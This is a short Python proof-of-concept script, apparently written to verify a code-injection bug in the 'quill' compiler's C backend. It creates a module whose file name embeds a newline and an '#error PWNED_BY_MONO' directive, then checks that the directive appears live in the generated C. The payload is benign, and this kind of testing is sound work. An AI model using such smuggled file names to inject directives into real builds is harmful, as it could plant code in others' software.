#!/usr/bin/env python3
"""Minimal PoC: module filename -> HIR monomorphized ADT C name -> #error.

Writes only under a fresh temp dir (quill-redteam-verify-cmp2/poc_run) and invokes the
existing release compiler with --emit-c.
"""
import pathlib
import tempfile
import shutil
import subprocess
import sys

QUILL = pathlib.Path(
    sys.argv[1] if len(sys.argv) > 1
    else "./target/release/quill"
)
ROOT = pathlib.Path(tempfile.gettempdir()) / "quill-redteam-verify-cmp2" / "poc_run"
MOD = "m\n#error PWNED_BY_MONO"

if ROOT.exists():
    shutil.rmtree(ROOT)
ROOT.mkdir(parents=True)

(ROOT / (MOD + ".quill")).write_text(
    "struct S { x: int }\n"
    "fn make_s() -> S { return S { x: 42 }; }\n"
)
(ROOT / "main.quill").write_text(
    'import "m\\n#error PWNED_BY_MONO" as h;\n'
    "fn main() {\n"
    "    let s = h.make_s();\n"
    "    let o = Some(s);\n"
    "    match o {\n"
    "        Some(v) => println(v.x),\n"
    "        None => println(0),\n"
    "    };\n"
    "}\n"
)

proc = subprocess.run(
    [str(QUILL), "build", "main.quill", "--emit-c"],
    cwd=ROOT,
    text=True,
    capture_output=True,
    timeout=60,
)
print("exit:", proc.returncode)
print("stderr head:")
print("\n".join(proc.stderr.splitlines()[:12]))
c_file = ROOT / ".quill" / "main.c"
if c_file.exists():
    lines = c_file.read_text().splitlines()
    hits = [(i + 1, line) for i, line in enumerate(lines) if "#error PWNED_BY_MONO" in line]
    print("generated C:", c_file)
    print("injected #error directive lines:", len(hits))
    for no, line in hits[:4]:
        print(f"  {no}: {line}")
else:
    print("generated C missing:", c_file)

if proc.returncode == 0 or "#error PWNED_BY_MONO" not in proc.stderr or not hits:
    sys.exit("PoC did not reproduce the injected active preprocessor directive")
